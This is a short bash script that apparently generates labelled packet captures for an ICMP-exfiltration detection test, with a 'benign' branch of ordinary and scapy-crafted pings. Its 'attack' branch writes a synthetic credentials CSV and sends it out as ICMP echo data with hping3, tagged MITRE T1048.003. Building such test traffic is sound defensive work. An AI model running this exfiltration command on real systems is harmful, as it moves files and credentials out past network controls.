#!/bin/bash
# One branch per trace (MODE = trace name without .pcap); an unknown mode fails.
set -u
host="$1"; mode="$2"
sleep 4
VIP=$(getent hosts "$host" | awk '{print $1}')
echo "victim=$VIP mode=$mode"
case "$mode" in
  attack)   # T1048.003 ICMP exfiltration with hping3: file bytes as ICMP echo-request data (-1 -E file -d size)
    { echo "username,password,email,department"; for i in $(seq 1 60); do echo "user$i,Passw0rd!$i,user$i@corp.example,finance"; done; } > /tmp/exfil.csv
    timeout 30 hping3 -1 -E /tmp/exfil.csv -d 500 -c 12 -i u500000 "$VIP"; rc=$?; [ $rc -le 1 ] || exit 1 ;;
  benign)   # ordinary pings: Linux iputils (default and -s 1200), Windows-style and BSD-style payloads (scapy, raw socket)
    ping -c 5 -i 0.5 "$VIP" || exit 1; ping -c 3 -s 1200 -i 0.5 "$VIP" || exit 1
    python3 - "$VIP" <<'EOF' || exit 1
import sys, time
from scapy.all import IP, ICMP, Raw, send
d = sys.argv[1]
for s in range(4):   # Windows ping.exe default: 32 bytes "abcdefghijklmnopqrstuvwabcdefghi"
    send(IP(dst=d)/ICMP(id=1, seq=100+s)/Raw(b"abcdefghijklmnopqrstuvwabcdefghi"), verbose=0); time.sleep(0.5)
for s in range(3):   # BSD/macOS ping: 8-byte timeval then bytes 0x08,0x09,...
    send(IP(dst=d)/ICMP(id=2, seq=s)/Raw(bytes(8) + bytes(range(8, 56))), verbose=0); time.sleep(0.5)
EOF
    ;;
  *) echo "Error: mode '$mode' has no branch in gen.sh" >&2; exit 2;;
esac
